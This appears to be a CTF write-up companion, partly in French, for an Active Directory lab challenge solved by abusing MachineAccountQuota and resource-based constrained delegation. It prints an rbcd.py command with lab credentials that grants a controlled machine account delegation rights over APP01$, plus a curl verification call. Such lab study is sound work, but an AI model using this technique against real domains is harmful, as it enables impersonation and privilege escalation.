# FBI Valdoria : Q12 · Core Systems (100 pts)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4690AADA8D2A34A8`
> Repository: DazBot13-boopt/hackerlab-benin-2026-wu
> Original path: fbi-ad/12-core-systems.md
> Source: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/fbi-ad/12-core-systems.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hackerlab Benin 2026 Wu
**Difficulty:** 

## Description

Abus de MachineAccountQuota + RBCD (Resource-Based Constrained Delegation) sur APP01$. Avec les credentials svc_web, on crée un compte machine contrôlé puis on écrit la propriété msDS-AllowedToActOnBehalfOfOtherIdentity d'APP01 pour l'autoriser à nous usurper. Flag : <REDACTED_FLAG>

## Concept

Abus de MachineAccountQuota + RBCD (Resource-Based Constrained Delegation) sur APP01$. Avec les credentials svc_web, on crée un compte machine contrôlé puis on écrit la propriété msDS-AllowedToActOnBehalfOfOtherIdentity d'APP01 pour l'autoriser à nous usurper. Flag : <REDACTED_FLAG>

## Objective

Reproduce the documented solution for FBI Valdoria : Q12 · Core Systems (100 pts) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Ajout de l'ACE RBCD
- 3. Validation

## Tools

curl, smbclient

## Phases

### analysis: 2. Ajout de l'ACE RBCD

Via LDAP, on écrit msDS-AllowedToActOnBehalfOfOtherIdentity sur APP01$ avec un SDDL qui autorise EVIL01$ :

```bash
rbcd.py -delegate-from 'EVIL01$' \
        -delegate-to 'APP01$' \
        -dc-ip 172.28.X.2 -action write \
        'valdoria.fbi.lab/svc_web:W3bSvc!2024@FBI'
```

### analysis: 3. Validation

Un endpoint de validation sur APP01 confirme l'exploitation :

```bash
curl -u 'svc_web:W3bSvc!2024@FBI' \
     -X POST http://172.28.X.4:8446/verify/rbcd
# {"status":"verified","target":"APP01$"}
```

## Source

- Repository: `DazBot13-boopt/hackerlab-benin-2026-wu`
- Path: `fbi-ad/12-core-systems.md`
- Commit: `facce28709e521f4750037cadaaef9d6356eb723`
- URL: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/fbi-ad/12-core-systems.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
